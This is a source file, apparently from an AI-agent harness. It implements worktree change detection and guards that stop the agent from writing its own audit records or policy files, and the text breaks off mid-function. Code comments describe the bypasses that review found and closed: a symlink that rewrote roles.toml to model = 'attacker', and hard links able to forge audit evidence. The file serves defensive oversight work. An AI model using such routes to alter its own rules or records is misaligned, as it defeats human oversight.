/**
 * A cheap, deterministic stamp of the worktree: which files exist, and their
 * size and mtime.
 *
 * Used only to answer "did this shell command change anything?" — the question
 * the anti-flailing nudge was getting wrong. In the 48-task benchmark arm, 49
 * of the 50 nudged trials had made no `write`/`edit` call at all, because the
 * model was editing through heredocs and `sed -i`; the counter saw an idle
 * agent and told a working one to stop.
 *
 * Observation, not inference: a pattern list over `sed|tee|make` would be a
 * behaviour-deciding rule living outside the content-hashed surface, and it
 * would be wrong on the first command it had not been taught. It never reads
 * file contents.
 *
 * Returns null when the tree cannot be stamped, which callers must read as
 * "unknown", never as "unchanged". A walk that reached WALK_MAX_FILES is one of
 * those. It used to return a stamp of the first 20,000 files it happened to
 * visit, and on a 30,000-file tree 7 of 20 sampled single-file edits did not
 * move it (#62): a partial answer reported as a whole one, so the command was
 * recorded as changing nothing and counted toward the nudge.
 *
 * A tree of STAMP_WALK_BELOW files or more, inside a git work tree, is asked of
 * git (gitStampOf) instead. The walk stat'd every file in JS before AND after
 * every command: per tool turn, 50ms at 0 files, 104ms at 5k and 260ms at 20k,
 * where goose stayed flat at ~22ms (#62, UX1c). Smaller trees, and trees
 * outside git, are walked as they always were.
 */
export function worktreeStampOf(ctx: ToolContext, alsoRoot?: string): string | null {
  try {
    const below = ctx.stampWalkBelow ?? STAMP_WALK_BELOW;
    const h = createHash("sha256");
    // A second root, when the shell is working somewhere else. This walked only
    // ctx.root, so a task whose work is an apt install, an /etc config or a
    // system service could never move the stamp — and the anti-flailing nudge
    // fired on an agent that was working correctly. One trial printed
    // "98 call(s) without changing a file" immediately after postconf -e,
    // service start and chown, with two of its tests already passing. The
    // nudge was not wrong to fire on its premise; the premise was false.
    //
    // Either root unknown makes the whole stamp unknown, even when the other
    // one moved. Weaker than it could be; never wrong.
    const roots = alsoRoot && alsoRoot !== ctx.root ? [ctx.root, alsoRoot] : [ctx.root];
    for (const base of roots) {
      // Small: walked, exact under its bound and cheaper than starting git.
      // Null here only means "bigger than that".
      let one: string | null | undefined = walkStampOf(base, below);
      if (one === null) {
        one = gitStampOf(base);
        if (one === undefined) one = walkStampOf(base, WALK_MAX_FILES);
      }
      if (one === null) return null;
      // Which method made it is inside `one`: a git stamp and a walk stamp of
      // the same tree are different digests, so a root that changes method
      // between before and after reads as moved, never as unchanged. It can
      // only change method by gaining or losing files across the bound -- a
      // change -- or, at worst, files under .gnomon/ or .gnomon-loops/, which
      // the bound counts and the stamp ignores: reported as moved, never hid.
      h.update(`${base}\0${one}\n`);
    }
    return h.digest("hex");
  } catch {
    return null;
  }
}

/**
 * Did the worktree move? Only a stamp taken on both sides can say so. Three
 * answers, and the third is not a spelling of the second:
 *
 *   true   both stamps exist and differ;
 *   false  both stamps exist and agree;
 *   null   either side could not be stamped -- unknown.
 *
 * This returned false for unknown, on the reasoning that unknown must not read
 * as changed (that would disarm the nudge). That half holds. Reading it as
 * unchanged is the same mistake the other way: it counts a working agent's
 * commands toward "N calls without changing a file". So unknown is said, and
 * the nudge, the fold, the verify gate and the audit each decide what it means
 * for them (prompt_loop.ts).
 */
export function worktreeMoved(
  ctx: ToolContext,
  before: string | null,
  alsoRoot?: string
): boolean | null {
  if (before === null) return null;
  const after = worktreeStampOf(ctx, alsoRoot);
  if (after === null) return null;
  return after !== before;
}

/**
 * The stamp's exclusions, as a question about one path relative to the root
 * being stamped. Shared by the walk and the git stamp, so the two give the same
 * answer about the same tree.
 *
 * .gnomon/ has its own stamp (surfaceHashOf) and its own meaning; a surface
 * edit is drift, not progress.
 *
 * .gnomon-loops/ is gnomon's OWN state, the same family as .gnomon-audit and
 * .gnomon-sessions in NEVER_WALKED: `gnomon loop install` puts cron on a
 * schedule and every tick appends to cron.log and rewrites <loop>.json. That
 * made the tree move under a step that changed nothing, so `worktree_changed`
 * came back true for read-only work and the anti-flailing nudge lost its
 * premise -- exactly what adding coverage/ to NEVER_WALKED fixed on 2026-09-05,
 * arriving instead through a directory the harness writes itself. It is
 * excluded HERE rather than in NEVER_WALKED so glob and grep can still read it;
 * only the "did the agent change anything" question ignores it. (String, not
 * loops.ts's LOOP_STATE_DIR: loops.ts imports this module.)
 *
 * NEVER_WALKED itself the walk applies on its own. git has never heard of it,
 * so a path git lists is checked against it here: otherwise an un-ignored
 * `.gnomon-shadow/` or `coverage/` comes back into the stamp through git status,
 * and with it the false "changed" each was added to the list to stop.
 */
function stampSkips(rel: string, isDir: boolean): boolean {
  const segs = rel.replace(/\/+$/, "").split("/");
  if (segs[0] === ".gnomon" || segs[0] === ".gnomon-loops") return true;
  const dirs = isDir ? segs : segs.slice(0, -1);
  return dirs.some((d) => NEVER_WALKED.has(d));
}

/**
 * Below this many files the walk is the cheaper stamp, and the stamp walks.
 *
 * A git stamp costs a process (two, the first time): on an NVIDIA GB10 ~3.5ms a status
 * at 0 files, against the walk's 0.2ms, and the walk catches up at about 700
 * files. On the Windows runner a git process costs ~35ms -- this repository's
 * own 482-file tree took ~45ms more a stamp through git than walked, and a
 * 26-call test that passed in 3.9s on master ran out its 5s. Where the walk
 * pays ~4us a file on Linux and several times that on NTFS, 2,000 leaves
 * small trees, which is most daily work, as fast as they were, and sends
 * everything past it to git, where the walk's cost and its cap were the bug.
 */
const STAMP_WALK_BELOW = 2_000;

/**
 * The walk. Null when it reached `max`: the files past it were never looked
 * at, so a stamp would describe part of the tree while claiming to describe
 * all of it. At WALK_MAX_FILES that is "unknown"; at a smaller bound it is
 * the caller's cue to ask git instead.
 */
function walkStampOf(base: string, max: number): string | null {
  const files = walkFiles(base, base, max);
  if (files.length >= max) return null;
  const h = createHash("sha256");
  h.update("walk\n");
  for (const rel of files) {
    if (stampSkips(rel, false)) continue;
    let st: Stats;
    try {
      st = statSync(join(base, rel));
    } catch {
      continue; // vanished mid-walk: the next stamp will differ anyway
    }
    h.update(`${rel}:${st.size}:${st.mtimeMs}\n`);
  }
  return h.digest("hex");
}

/**
 * Every file under `base` as `path -> "size:mtime"`, by the stamp's own walk
 * and exclusions. Null when the walk reached `max`, for the same reason the
 * stamp is: a partial listing would read as "these are all the files".
 *
 * For where git cannot say what changed (no repository, as in a benchmark
 * container's /app): diffing two of these names the files a turn created,
 * changed or removed, including those written through the shell. Stat only,
 * never contents.
 */
export function statSnapshot(base: string, max: number = WALK_MAX_FILES): Map<string, string> | null {
  try {
    const files = walkFiles(base, base, max);
    if (files.length >= max) return null;
    const out = new Map<string, string>();
    for (const rel of files) {
      if (stampSkips(rel, false)) continue;
      try {
        const st = statSync(join(base, rel));
        out.set(rel, `${st.size}:${st.mtimeMs}`);
      } catch {
        // vanished mid-walk: absent from this snapshot, which is what it is
      }
    }
    return out;
  } catch {
    return null;
  }
}

/** Paths created, changed or removed between two statSnapshots, sorted. */
export function statChangedPaths(before: Map<string, string>, after: Map<string, string>): string[] {
  const out: string[] = [];
  for (const [p, v] of after) if (before.get(p) !== v) out.push(p);
  for (const p of before.keys()) if (!after.has(p)) out.push(p);
  return out.sort();
}

/** A status this slow is worth falling back from, not waiting on twice a command. */
const GIT_STAMP_TIMEOUT_MS = 5_000;
/** Far past what a WALK_MAX_FILES budget of listed paths can print. */
const GIT_STAMP_MAX_BUFFER = 32 * 1024 * 1024;

/** stdout of one git call in `cwd`, or null if it did not start or did not exit 0. */
function stampGit(cwd: string, args: string[]): string | null {
  const r = safeGit(args, {
    cwd,
    stdio: ["ignore", "pipe", "ignore"],
    timeout: GIT_STAMP_TIMEOUT_MS,
    maxBuffer: GIT_STAMP_MAX_BUFFER,
    hot: true,
  });
  return r.error || r.status !== 0 ? null : r.stdout;
}

/** The directory holding the nearest `.git` at or above `dir`, or null. */
function nearestDotGit(dir: string): string | null {
  for (let d = resolve(dir); ; ) {
    if (existsSync(join(d, ".git"))) return d;
    const up = dirname(d);
    if (up === d) return null;
    d = up;
  }
}

/**
 * Where `base` sits inside its git work tree, as git spells it ("" at the top,
 * "sub/dir/" below it), or null when base is not in a work tree.
 *
 * The prefix, not `--show-toplevel`: git prints the toplevel as a real path,
 * and the root may not be one -- macOS's tmpdir is /var -> /private/var, a
 * Windows temp path can carry 8.3 short names. Joined to the toplevel, every
 * listed path would come out "outside" the root and the stamp would fall back
 * to the walk for exactly the trees it was written for. Stripping git's own
 * prefix and joining the rest to `base` never compares two spellings of a path.
 *
 * Asked once per root rather than twice per command: it costs as much as the
 * status call it serves, ~2ms each on an NVIDIA GB10, and at 0 files that doubled the
 * stamp. The cached answer is reused only while the nearest `.git` above the
 * root is the one it was given under, so a `git init` or an `rm -rf .git` asks
 * again. GIT_DIR or GIT_WORK_TREE in the environment puts the repository where
 * no `.git` check can see, so with either set it always asks.
 *
 * `refreshed` is whether this process has run one ordinary status here yet;
 * see gitStampOf.
 */
interface GitRoot {
  near: string | null;
  prefix: string | null;
  refreshed: boolean;
}
const gitRoots = new Map<string, GitRoot>();

function gitRootOf(base: string): GitRoot | null {
  const envRepo = process.env.GIT_DIR !== undefined || process.env.GIT_WORK_TREE !== undefined;
  const near = nearestDotGit(base);
  // No .git anywhere above and none named by the environment: git's own
  // discovery would find nothing either, and a process to hear that costs ms.
  if (near === null && !envRepo) return null;
  const hit = gitRoots.get(base);
  if (hit && hit.near === near && !envRepo) return hit.prefix === null ? null : hit;
  const out = stampGit(base, ["rev-parse", "--is-inside-work-tree", "--show-prefix"]);
  const [inside, prefix] = (out ?? "").split("\n");
  const answer = inside === "true" && prefix !== undefined ? prefix : null;
  const entry: GitRoot = {
    near,
    prefix: answer,
    // Asked again under GIT_DIR, or after a .git appeared: the same repository
    // keeps the one refresh it already had.
    refreshed: hit !== undefined && hit.near === near && hit.prefix === answer && hit.refreshed,
  };
  gitRoots.set(base, entry);
  return answer === null ? null : entry;
}

/**
 * The stamp, asked of git. undefined when git cannot answer for this root --
 * not a work tree, no git, a failed or slow status, or a root git itself
 * ignores -- and the caller walks instead. null when git answered and the stamp
 * is still unknown: the budget below ran out.
 *
 * What it hashes:
 *   - HEAD's commit id. Every tracked file git does not list is identical to
 *     its copy there, so the id stands in for all of them. Without it a
 *     `git checkout` or `git pull` from one clean tree to another reads as no
 *     change.
 *   - every path `git status` lists -- modified, staged, deleted, renamed,
 *     untracked, ignored -- with its size and mtime, as the walk took them.
 *     Not git's status letters: those describe the index, and `git add` moves
 *     the index, not the tree. The walk never counted staging as work; nor
 *     does this.
 *   - the files inside a directory git lists without looking into: an ignored
 *     directory (`! out/`), a nested repository (`? vendor-x/`), a submodule.
 *     Walked, against the same budget.
 *
 * Ignored files are in it on purpose. The question is "did the agent change
 * the project", not "did it change what git tracks": a `.env` written for a
 * config task or a binary from `make` is gitignored and IS the work, and a
 * stamp blind to it fires the nudge on an agent doing its job -- the failure
 * this stamp exists to prevent. The walk saw them, so this does. What the walk
 * never entered (NEVER_WALKED) stays out, through stampSkips.
 *
 * One deliberate difference from the walk: a tracked file rewritten with the
 * same bytes (`touch`, a formatter that changed nothing) moved the walk's stamp
 * and does not move this one. git compares content, and that is the better
 * answer to the question.
 *
 * Locks. Every status after the first passes `--no-optional-locks`: this runs
 * beside the operator's own git and the agent's, a status that refreshes the
 * index holds index.lock while it does, and a `git commit` landing in that
 * moment fails. Editors pass it for the same reason. The FIRST status per root
 * per process is an ordinary one, refresh and all, because a racy index never
 * heals without one. A repository built and committed in one go -- a benchmark
 * fixture, a scaffold, a fresh clone's last second -- has entries git cannot
 * trust by stat and re-reads on every status. Measured: a 2,000-file one costs
 * ~20ms a status until refreshed and ~5ms after, and gnomon's own turn-start
 * `git diff --numstat HEAD` does not refresh it. One status as the operator
 * would run it, once a session, is the cost of not paying that twice a
 * command for the rest of it.
 *
 * Cost, measured on an NVIDIA GB10 under load (refreshed index; walk in brackets): one
 * status 3.5ms at 0 files [0.2], 8.7ms at 5k [39], 25ms at 20k [162] and 53ms
 * at 50k [131, and 12 of 20 edits missed] -- git's parallel lstat of the index
 * and a readdir of every directory, in C. Small trees never get here
 * (STAMP_WALK_BELOW). The JS side is O(listed paths), in daily work the
 * handful being edited. There is no cap on the tracked tree: WALK_MAX_FILES
 * bounds only what has to be stat'd here, and past it the stamp is unknown
 * rather than partial.
 */
function gitStampOf(base: string): string | null | undefined {
  const root = gitRootOf(base);
  if (root === null || root.prefix === null) return undefined;
  const prefix = root.prefix;
  const out = stampGit(base, [
    ...(root.refreshed ? ["--no-optional-locks"] : []),
    "status",
    "--porcelain=v2",
    "-z",
    "--branch",
    "--no-ahead-behind",
    "--untracked-files=all",
    "--ignored=matching",
    "--",
    ".",
  ]);
  if (out === null) {
    gitRoots.delete(base);
    return undefined;
  }
  root.refreshed = true;

  // Collected, then sorted: git prints tracked changes, then untracked, then
  // ignored, so `git add` would reorder the same files into a new stamp.
  let head = "";
  const lines: string[] = [];
  let budget = WALK_MAX_FILES;
  const recs = out.split("\0");
  for (let i = 0; i < recs.length; i++) {
    const rec = recs[i]!;
    if (rec === "") continue;
    if (rec.startsWith("# branch.oid ")) {
      head = rec;
      continue;
    }
    // The other headers name the branch and its upstream. `git checkout -b`
    // and `git fetch` change them, and change no file.
    if (rec.startsWith("#")) continue;
    // Space-separated fields before the path, per porcelain v2. A rename or
    // copy (`2`) is followed by its original path as a record of its own.
    const kind = rec[0];
    const fields =
      kind === "1" ? 8 : kind === "2" ? 9 : kind === "u" ? 10 : kind === "?" || kind === "!" ? 1 : -1;
    // A record this parser was not written for: let the walk answer rather
    // than hash something misread.
    if (fields < 0) return undefined;
    let at = 0;
    for (let f = 0; f < fields; f++) {
      const space = rec.indexOf(" ", at);
      if (space < 0) return undefined;
      at = space + 1;
    }
    const paths = [rec.slice(at)];
    if (kind === "2") paths.push(recs[++i] ?? "");

    for (const p of paths) {
      // git lists the root itself, or a directory holding it, when the whole
      // root is ignored or untracked (`! out/` asked from out/deep/). git has
      // nothing to add there, so the walk answers.
      if (!p.startsWith(prefix) || p.length === prefix.length) return undefined;
      // A trailing slash is git saying "directory, not looked into".
      const rel = p.slice(prefix.length).replace(/\/$/, "");
      const abs = join(base, rel);
      if (stampSkips(rel, p.endsWith("/"))) continue;
      let st: Stats | undefined;
      try {
        // lstat, not stat: a listed symlink is stamped as the link and never
        // followed out of the tree -- the line the walk draws too.
        st = lstatSync(abs);
      } catch {
        st = undefined;
      }
      if (st === undefined) {
        // Deleted, or the old side of a rename.
        lines.push(`${rel}:-`);
      } else if (st.isDirectory()) {
        const files = walkFiles(abs, abs);
        budget -= files.length;
        if (files.length >= WALK_MAX_FILES || budget < 0) return null;
        for (const f of files) {
          let fst: Stats;
          try {
            fst = statSync(join(abs, f));
          } catch {
            continue;
          }
          lines.push(`${rel}/${f}:${fst.size}:${fst.mtimeMs}`);
        }
      } else {
        if (--budget < 0) return null;
        lines.push(`${rel}:${st.size}:${st.mtimeMs}`);
      }
    }
  }
  lines.sort();
  return createHash("sha256").update(`git\n${head}\n${lines.join("\n")}\n`).digest("hex");
}

/**
 * gnomon's own records: the audit trail and skill-trial reports.
 *
 * Found in review of the skill-trial work (2026-11): any role without a
 * `write_allow` -- `implement` in the scaffold -- could `write` a line into
 * `.gnomon-audit/`, and so could a shell redirect. The trail is the evidence a
 * governed run is judged by afterwards, and `gnomon skill accept --evidence`
 * cites a `skill_trial` record in it: an agent that can append records can
 * forge the evidence for its own skill. Hash chaining does not stop that --
 * audit.ts says so -- and the agent never needs to write here, so the
 * directories bind every role, like the surface, with no consent path.
 *
 * The same limit as write_allow on the shell: a target the command names is
 * judged; what a script file does is not. `[audit.attest]` is what makes a
 * forged trail detectable.
 */
export const RECORD_DIRS = [".gnomon-audit", ".gnomon-trials", ".gnomon-sessions"] as const;

function recordDirs(ctx: ToolContext): string[] {
  const root = resolve(ctx.root);
  const dirs = RECORD_DIRS.map((d) => join(root, d));
  // A surface that moved its trail ([audit] dir) or its session store
  // ([session] dir) moved what needs guarding.
  const cfg = ctx.config?.config as { audit?: { dir?: unknown }; session?: { dir?: unknown } } | undefined;
  for (const declared of [cfg?.audit?.dir, cfg?.session?.dir]) {
    if (typeof declared === "string" && declared.trim()) {
      const d = isAbsolute(declared) ? resolve(declared) : resolve(root, declared);
      if (!dirs.includes(d)) dirs.push(d);
    }
  }
  return dirs;
}

/**
 * A path as a case-insensitive filesystem sees it. On Windows and macOS (by
 * default) `.GNOMON-AUDIT` IS `.gnomon-audit`, and Windows also drops trailing
 * dots and spaces from a name, so `.gnomon-audit.` is the trail too. Found in
 * re-review: both reached the trail past a byte-wise comparison. Over-inclusive
 * on a case-sensitive APFS volume, which costs a refusal of a path that merely
 * looks like the trail -- the direction the surface guard errs in as well.
 */
export function recordPathKey(p: string, platform: NodeJS.Platform = process.platform): string {
  if (platform !== "win32" && platform !== "darwin") return p;
  const parts = p.split(/[\\/]/);
  return parts
    .map((c) => (platform === "win32" && c !== "." && c !== ".." ? c.replace(/[. ]+$/, "") : c).toLowerCase())
    .join("/");
}

/** Whether a resolved path is inside one of gnomon's record directories. */
export function inRecordDir(ctx: ToolContext, abs: string): boolean {
  const under = (base: string, p: string): boolean => {
    const rel = relative(recordPathKey(base), recordPathKey(p));
    return !escapesBase(rel);
  };
  // Lexical OR realpath, for the reason inSurface gives: a symlink can alias
  // the directory from either side.
  return recordDirs(ctx).some(
    (d) => under(realpathOrSelf(d), realpathOfNearest(abs)) || under(d, resolve(abs))
  );
}

/**
 * Whether an existing file is a hard link to a record. A hard link is the
 * same file under a second name, so `write hl.jsonl` on one made earlier
 * writes the trail -- re-review did exactly that with `ln`. Only a file with
 * more than one link is checked, and then against the record directories'
 * files (bounded), so the common write costs one stat.
 */
export function hardLinkedToRecord(ctx: ToolContext, abs: string): boolean {
  // Past the walk's budget this answers no, as it always has: a record written
  // through an unchecked link still changes under the record guard
  // (record_guard.ts), which stops the turn.
  return hardLinkIn(recordDirs(ctx), abs) === "yes";
}

/**
 * Whether an existing file is a hard link to a file in the surface. The same
 * hole `hardLinkedToRecord` closed for the records, found open for `.gnomon/`
 * by the orthogonality suite (LN8): with `p.toml` a hard link to
 * `.gnomon/policy.toml`, `write p.toml` rewrote the approval policy with
 * TOOL_OK, under `strict`, and no drift was reported, because neither arm of
 * inSurface sees a second name for the same inode. Fails closed past the
 * budget: a surface that large is not one gnomon can vouch for anyway.
 */
export function hardLinkedToSurface(surfaceDir: string, abs: string): boolean {
  return hardLinkIn([surfaceDir], abs) !== "no";
}

/**
 * Whether `abs` is the same file (inode) as one under `dirs`. Only a file with
 * more than one link is looked for, so the common write costs one stat. The
 * walk is bounded, and reads each directory in byte order so that which files
 * the bound covers does not depend on the filesystem's enumeration order
 * (GV17): the same tree gets the same decision on every machine.
 */
function hardLinkIn(dirs: string[], abs: string, budget = 20_000): "yes" | "no" | "unknown" {
  let st: ReturnType<typeof statSync>;
  try {
    st = statSync(abs);
  } catch {
    return "no";
  }
  if (!st || !st.isFile() || st.nlink < 2) return "no";
  let left = budget;
  let ranOut = false;
  const walk = (dir: string): boolean => {
    let entries: Dirent[];
    try {
      entries = readdirSync(dir, { withFileTypes: true }).sort((a, b) =>
        a.name < b.name ? -1 : a.name > b.name ? 1 : 0
      );
    } catch {
      return false;
    }
    for (const e of entries) {
      if (--left < 0) {
        ranOut = true;
        return false;
      }
      const p = join(dir, e.name);
      if (e.isDirectory()) {
        if (walk(p)) return true;
        if (ranOut) return false;
      } else if (e.isFile()) {
        try {
          const o = statSync(p);
          if (o.ino === st.ino && o.dev === st.dev) return true;
        } catch {
          /* gone since the listing */
        }
      }
    }
    return false;
  };
  for (const d of dirs) {
    if (walk(d)) return "yes";
    if (ranOut) return "unknown";
  }
  return "no";
}

const RECORD_WHY =
  `These directories are gnomon's own record of what was done here -- the audit ` +
  `trail, skill-trial reports and session snapshots -- and no role may read, write or ` +
  `remove them. A record the agent could write is not evidence of anything, and a ` +
  `record it could read leaks prior sessions across turns and roles.`;

function recordRefusal(tool: string, path: string): Precheck {
  return {
    rule: "record",
    code: TOOL_DENIED,
    content: `Refused: "${path}" is inside gnomon's own records.\n\n${RECORD_WHY}`,
    summary: `${tool} ${path} — refused (gnomon's records)`,
  };
}

export function inSurface(ctx: ToolContext, abs: string): boolean {
  // Lexical OR realpath. Either one landing inside `.gnomon/` makes it a
  // surface write, because a symlink can move the surface hash from BOTH
  // sides and neither check alone sees both.
  //
  // Realpath alone was the first fix, for the outside-in direction: comparing
  // lexical paths let a symlink inside the repo (`glink -> .gnomon`) read as
  // an ordinary file, so `write glink/roles.toml` skipped the strict/consent
  // gate while the write still landed in .gnomon/.
  //
  // But realpath ALONE reopened the same hole inside-out, and that half was
  // strictly worse because it needs no aliasing directory — just one symlink
  // inside the surface. Measured, on a fresh root with allow="strict" (the
  // default, under which the agent may not touch its surface at all):
  // with `.gnomon/roles.toml -> ../build/roles.toml`, `write .gnomon/roles.toml`
  // returned TOOL_OK "(+1 −1)", rewrote roles.toml from model = "trusted" to
  // model = "attacker", and moved the surface hash 85d60b5e66cd -> 41e464031142.
  // The realpath arm judged it outside (its real path is build/), so no gate
  // ran; collectSurface hashes with statSync, which FOLLOWS the link, so the
  // surface it is judged by moved anyway. Same result one directory up:
  // `.gnomon/vendor -> ../build` made `write .gnomon/vendor/x.toml` a TOOL_OK
  // surface write, hash 5959ca6d666d -> bf7f28ce7360.
  //
  // The sandbox catches only the subset whose link leaves the root entirely
  // (that one returns TOOL_OUT_OF_SANDBOX), so it is not a second line of
  // defence for the in-root case above — the common one, since `.gnomon/` sits
  // in the repository the agent is editing.
  //
  // This is the rule the whole design rests on: the agent must not be able to
  // rewrite the rules it is judged by. So the guard is deliberately
  // over-inclusive. A false positive costs one consent prompt on a path that
  // merely looks like the surface; a false negative costs the pillar.
  const surfaceLexical = ctx.config?.gnomonDir
    ? resolve(ctx.config.gnomonDir)
    : resolve(ctx.root, ".gnomon");
  // The surface may itself be reached through a symlinked parent (a checkout
  // on another volume, a /tmp that is really /private/tmp); realpath that side
  // so an ordinary layout does not read as an escape.
  const surfaceReal = realpathOrSelf(surfaceLexical);
  // Compared as the filesystem compares names (LN8). On macOS by default, and
  // on Windows, `.GNOMON/policy.toml` IS `.gnomon/policy.toml`, and neither arm
  // below saw it: the lexical one compares bytes, and on macOS the realpath
  // one keeps the case it was given. The record rule already folds case this
  // way (recordPathKey); the surface did not. Identity on Linux. Over-inclusive
  // on a case-sensitive APFS volume, the direction this guard errs in.
  const under = (base: string, p: string): boolean => {
    const rel = relative(recordPathKey(base), recordPathKey(p));
    return !escapesBase(rel);
  };
  // `abs` arrives already `resolve()`d by resolveInRoot, so `..` is collapsed
  // and the lexical arm cannot be walked out of and back in.
  //
  // The third arm is a second NAME for a surface file: a hard link has no
  // path that leads into .gnomon/, lexical or real, and writing it writes the
  // surface all the same (LN8).
  return (
    under(surfaceReal, realpathOfNearest(abs)) ||
    under(surfaceLexical, resolve(abs)) ||
    hardLinkedToSurface(surfaceLexical, abs)
  );
}

export function writeAllowed(
  ctx: ToolContext,
  abs: string
): { ok: true } | { ok: false; rel: string; listed: string } {
  const allowed = ctx.writeAllow?.filter((p) => p.trim().length > 0) ?? [];
  if (allowed.length === 0) return { ok: true };
  // Resolved, not lexical. resolveInRoot and inSurface both realpath here --
  // the first because "a symlink inside the repository pointing anywhere on the
  // filesystem passed this check untouched", the second because otherwise "the
  // surface pillar is bypassable by a single symlink". write_allow was the one
  // guard left out, so a symlink inside an allowed directory could point
  // anywhere and still count as allowed.
  const rel = relative(realpathOrSelf(resolve(ctx.root)), realpathOfNearest(abs))
    .split(sep)
    .join("/");
  const ok = allowed.some((pattern) => {
    try {
      // Case-insensitive where the filesystem is: `SRC/x.ts` IS `src/x.ts`
      // on Windows, and refusing it was a false refusal with no workaround.
      return globToRegExp(pattern, process.platform === "win32" ? "i" : "").test(rel);
    } catch {
      return false;
    }
  });
  return ok
    ? { ok: true }
    : { ok: false, rel, listed: allowed.map((p) => `"${p}"`).join(", ") };
}


// A scoped task constrains BOTH the name that changes in a Git diff and the
// object written. Links and ambiguous filesystem errors abstain rather than
// projecting an allow decision onto an object we cannot identify.
export function runWriteAllowed(ctx: ToolContext, abs: string): ReturnType<typeof writeAllowed> {
  const run = ctx.writeAllowRun;
  if (run === undefined) return { ok: true };
  const root = resolve(ctx.root);
  const rel = relative(root, abs).split(sep).join("/");
  const deny = { ok: false as const, rel, listed: run.map((p) => JSON.stringify(p)).join(", ") };
  if (!isRunScopePath(rel) || escapesBase(rel) || !run.some((p) => scopeGlobMatches(p, rel))) return deny;
  let at = root;
  const parts = rel.split("/");
  for (let i = 0; i < parts.length; i++) {
    at = join(at, parts[i]!);
    try {
      const s = lstatSync(at);
      if (s.isSymbolicLink() || (i < parts.length - 1 ? !s.isDirectory() :
        (!s.isDirectory() && (!s.isFile() || s.nlink !== 1 || (s.mode & 0o6000) !== 0)))) return deny;
    } catch (e) {
      if ((e as NodeJS.ErrnoException).code === "ENOENT") break;
      return deny;
    }
  }
  const physical = relative(realpathOrSelf(root), realpathOfNearest(abs)).split(sep).join("/");
  if (!isRunScopePath(physical) || escapesBase(physical) || !run.some((p) => scopeGlobMatches(p, physical))) return deny;
  const role = ctx.writeAllow?.filter((p) => p.trim().length > 0) ?? [];
  if (role.length && (!role.some((p) => scopeGlobMatches(p, rel)) || !role.some((p) => scopeGlobMatches(p, physical)))) return deny;
  return { ok: true };
}

const scopedRefusal = (tool: string, why: string): Precheck => ({
  rule: "write_allow", pattern: "run:write_allow", code: TOOL_DENIED,
  summary: tool + " — refused (task write scope)",
  content: "Refused (write_allow_run): " + why,
});

function scopedFileRefusal(tool: string, ctx: ToolContext, abs: string): Precheck | null {
  if (ctx.writeAllowRun === undefined) return null;
  const verdict = runWriteAllowed(ctx, abs);
  return verdict.ok ? null : scopedRefusal(tool, "This task does not permit the write to " + JSON.stringify(verdict.rel) + ".");
}

// The ordinary read-only approval classifier covers much more than a
// scoped task needs, including config-dependent programs and pipelines.
// Restrict the scoped form to one command with literal words and a small
// allow-list of read-only short options. This is intentionally incomplete:
// absence from the grammar means use the native reads/search tools instead.
function scopedReadOnlyBash(command: string, where: { root: string; cwd: string | null }): boolean {
  const text = command.trim();
  if (text !== command || !/^[A-Za-z0-9._+@/-]+(?: +[A-Za-z0-9._+@/-]+)*$/.test(text)) return false;
  const [prog, ...words] = text.split(/ +/);
  const flags: Readonly<Record<string, RegExp>> = {
    cat: /^-[AbEnsTtuv]+$/,
    grep: /^-[EFGchilnqsvwx]+$/,
    head: /^(?:-[0-9]+|-n)$/,
    tail: /^(?:-[0-9]+|-n)$/,
    wc: /^-[clmwL]+$/,
    ls: /^-[aAldh1]+$/,
  };
  if (prog === "true" || prog === "pwd") return words.length === 0 && readOnlyBash(command, where).readonly;
  if (!prog || !Object.hasOwn(flags, prog)) return false;
  const allowedFlag = flags[prog]!;
  if (words.some((w) => w.startsWith("-") && w !== "-" && w !== "--" && !allowedFlag.test(w))) return false;
  return readOnlyBash(command, where).readonly;
}

function scopedShellRefusal(command: string, ctx: ToolContext): Precheck | null {
  if (ctx.writeAllowRun === undefined) return null;
  // The explicit Docker backend bounds arbitrary foreground commands using a
  // read-only source mount and private ephemeral writes, not a text parser.
  // Existing role rules, approval gates, and all other prechecks still apply.
  if (ctx.exec?.mode === "docker") return null;
  const where = { root: ctx.root, cwd: ctx.bashCwd === undefined ? ctx.root : ctx.bashCwd };
  if (scopedReadOnlyBash(command, where)) return null;
  // A single builtin with simple literal words and one literal redirection.
  // Never infer that a general script only writes targets extracted from its text.
  const out = /^echo(?: [A-Za-z0-9_+.@-]+)* +>>? +([A-Za-z0-9_.+@/-]+)$/;
  const m = out.exec(command);
  if (m && m[0] === command && where.cwd && resolve(where.cwd) === resolve(ctx.root) && isRunScopePath(m[1]!)) {
    return scopedFileRefusal("bash", ctx, resolve(ctx.root, m[1]!));
  }
  return scopedRefusal("bash", "The effects of this command are not bounded by the task write scope. Use write/edit for a permitted file or a read-only command.");
}

// An allow-list here is intentional: new or external tools do not silently
// acquire the right to mutate a workspace that was explicitly narrowed.
const RUN_SCOPE_TOOLS = new Set(["read", "write", "edit", "bash", "grep", "glob", "compute", "todo", "note", "webfetch", "task"]);

/**
 * `todo` — the checklist a long run is steered by.
 *
 * A turn that spans thirty tool calls loses the shape of what it set out to
 * do. The model re-derives the plan from the transcript every few steps, which
 * costs tokens and drifts; and whoever is watching cannot tell how far through
 * it is. An explicit list fixes both, and it is the model's own list rather
 * than the harness's guess at one.
 *
 * The whole list is replaced on every call rather than patched item by item.
 * A patch protocol needs stable identifiers, and identifiers a model invents
 * are a source of silent mismatches — "update item 3" against a list it has
 * since reordered. Replacing is idempotent and has no such failure.
 *
 * It touches no file and reaches nothing outside the session, so it is not in
 * MUTATING and costs no approval under `on_write`.
 */
async function todoTool(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  if (!ctx.todos) {
    return {
      code: TOOL_FAILED,
      content: "The checklist is unavailable in this run.",
      summary: "todo — unavailable",
    };
  }

  const raw = args.todos;
  if (!Array.isArray(raw)) {
    return {
      code: TOOL_FAILED,
      content:
        "todo takes `todos`: the complete list, e.g. " +
        '[{"content":"read the config","status":"completed"}]. ' +
        "Send the whole list every time — it replaces the previous one.",
      summary: "todo — no list",
    };
  }
  if (raw.length > 100) {
    return {
      code: TOOL_FAILED,
      content: "A checklist of more than 100 items is a plan that needs splitting.",
      summary: "todo — too many items",
    };
  }

  const todos: Todo[] = [];
  for (const item of raw) {
    const o = (item ?? {}) as Record<string, unknown>;
    const content = String(o.content ?? "").trim();
    if (!content) {
      return {
        code: TOOL_FAILED,
        content: "Every checklist item needs a non-empty `content`.",
        summary: "todo — empty item",
      };
    }
    const status = String(o.status ?? "pending");
    if (status !== "pending" && status !== "in_progress" && status !== "completed") {
      return {
        code: TOOL_FAILED,
        content:
